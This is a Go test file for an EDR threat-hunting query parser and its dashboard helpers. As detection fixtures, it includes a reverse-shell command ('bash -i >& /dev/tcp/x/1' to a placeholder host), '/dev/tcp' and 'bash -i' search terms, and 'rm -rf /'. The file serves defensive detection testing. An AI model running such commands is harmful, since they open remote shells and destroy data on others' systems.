package edr

import (
	"os/exec"
	"reflect"
	"regexp"
	"strings"
	"testing"
)

func TestParseHuntQueryForms(t *testing.T) {
	for q, want := range map[string]map[string]string{
		"host:web rule:ransom":        {"host": "web", "rule": "ransom"},
		"host: web rule: ransom":      {"host": "web", "rule": "ransom"},
		`cmdline: "/dev/tcp" exe:sh`:  {"cmdline": "/dev/tcp", "exe": "sh"},
		"cmdline: http://example.com": {"cmdline": "http://example.com"},
		`cmdline:"bash -i" host:web`:  {"cmdline": "bash -i", "host": "web"},
		`cmdline: 'rm -rf /'`:         {"cmdline": "rm -rf /"},
		`cmdline:don't host:a`:        {"cmdline": "don't", "host": "a"},
		"":                            {},
	} {
		if got, err := parseHuntQuery(q); err != nil || !reflect.DeepEqual(got, want) {
			t.Errorf("parseHuntQuery(%q) = %v %v, want %v", q, got, err, want)
		}
	}
	// What used to be skipped, which widened the hunt, is now refused.
	for _, q := range []string{"process", "host:web ransomware", "user:root", "host:web sevrity:high", "rule: host:web", "severity:", `host:""`, "host:a host:b", "cmdline:bash -i"} {
		if got, err := parseHuntQuery(q); err == nil {
			t.Errorf("parseHuntQuery(%q) = %v, want an error", q, got)
		}
	}
	f := Finding{Evidence: Event{Command: "bash -i >& /dev/tcp/x/1"}}
	yes, _ := parseHuntQuery("cmdline:/dev/tcp")
	no, _ := parseHuntQuery("cmdline:netcat")
	if !matchHunt(f, yes) || matchHunt(f, no) {
		t.Error("cmdline: must filter findings")
	}
}

// Runs the console's own sort and time helpers.
func TestDashboardSortAndTimeHelpers(t *testing.T) {
	node, err := exec.LookPath("node")
	if err != nil {
		t.Skip("node not installed")
	}
	src := dashSrc(t)
	var js strings.Builder
	for _, name := range []string{"fmtTime", "tblCmp", "tblCellText"} {
		body := regexp.MustCompile(`(?s)\n  function ` + name + `\(.*?\n  }\n`).FindString(src)
		if body == "" {
			t.Fatalf("function %s not found", name)
		}
		js.WriteString(body)
	}
	js.WriteString(`
const span = (t) => ({ textContent: t });
const stacked = { querySelector: () => ({ children: [span('70'), span('critical')] }) };
console.log([
  ['low', 'critical', 'info', 'medium', 'high'].sort(tblCmp).join(),
  fmtTime('0001-01-01T00:00:00Z'),
  fmtTime('2026-01-02T03:04:05Z'),
  tblCellText(stacked),
].join('|'));`)
	out, err := exec.Command(node, "-e", js.String()).CombinedOutput()
	if err != nil {
		t.Fatalf("node: %v\n%s", err, out)
	}
	if got, want := strings.TrimSpace(string(out)), "critical,high,medium,low,info|—|2026-01-02 03:04:05 UTC|70 critical"; got != want {
		t.Errorf("got %q, want %q", got, want)
	}
}

// rule: and severity: are properties of findings: a hunt that asks for one must not return every process and
// connection alongside.
func TestHuntProcessAndNetworkHonourFilters(t *testing.T) {
	e, n := Event{Host: "web", Executable: "/bin/sh"}, NetworkEvent{Host: "web"}
	for q, want := range map[string][2]bool{
		"":                     {true, true},
		"host:web":             {true, true},
		"host:db":              {false, false},
		"host:web exe:sh":      {true, false},
		"exe:sh":               {true, false},
		"rule:ransom":          {false, false},
		"severity:high":        {false, false},
		"host:web rule:ransom": {false, false},
		"cmdline:x":            {false, false},
	} {
		f, err := parseHuntQuery(q)
		if err != nil {
			t.Fatalf("%q: %v", q, err)
		}
		if got := [2]bool{matchHuntEvent(e, f), matchHuntNetwork(n, f)}; got != want {
			t.Errorf("%q: process, network = %v, want %v", q, got, want)
		}
	}
}
